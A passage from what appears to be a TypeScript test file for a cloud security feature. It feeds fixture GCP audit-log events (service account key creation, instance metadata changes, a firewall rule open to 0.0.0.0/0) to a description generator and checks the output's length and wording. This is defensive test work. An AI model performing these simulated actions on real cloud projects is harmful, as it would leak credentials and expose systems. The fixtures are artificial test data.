          request: { ...FULL_INSERT, serviceAccounts: [{ email: SA }] },
        }),
        ...[1, 2, 3].map((n) =>
          gcp("v1.compute.instances.setMetadata", { timestamp: at(n), authenticationInfo: long(n) }),
        ),
        gcp("google.iam.admin.v1.CreateServiceAccountKey", {
          serviceName: "iam.googleapis.com",
          resourceName: "projects/-/serviceAccounts/x",
          timestamp: at(10),
          authenticationInfo: auth(),
        }),
        gcp("v1.compute.firewalls.insert", {
          resourceName: "projects/proj-1/global/firewalls/open",
          timestamp: at(20),
          request: { network: net, allowed: [{ IPProtocol: "tcp" }], sourceRanges: ["0.0.0.0/0"] },
        }),
      ],
      "u1",
    )[0];
    expect(description.length).toBeLessThanOrEqual(1400);
    expect(description).toContain(`[recorded insert ${at(0)}`);
    expect(description).toContain(LEAD);
    expect(description).toMatch(/\d further not named; recorded facts: /);
    expect(description).toContain("(4 kinds); ");
    expect(description).toContain(LIMITS);
    expect(description.endsWith(END)).toBe(true);
  });
});
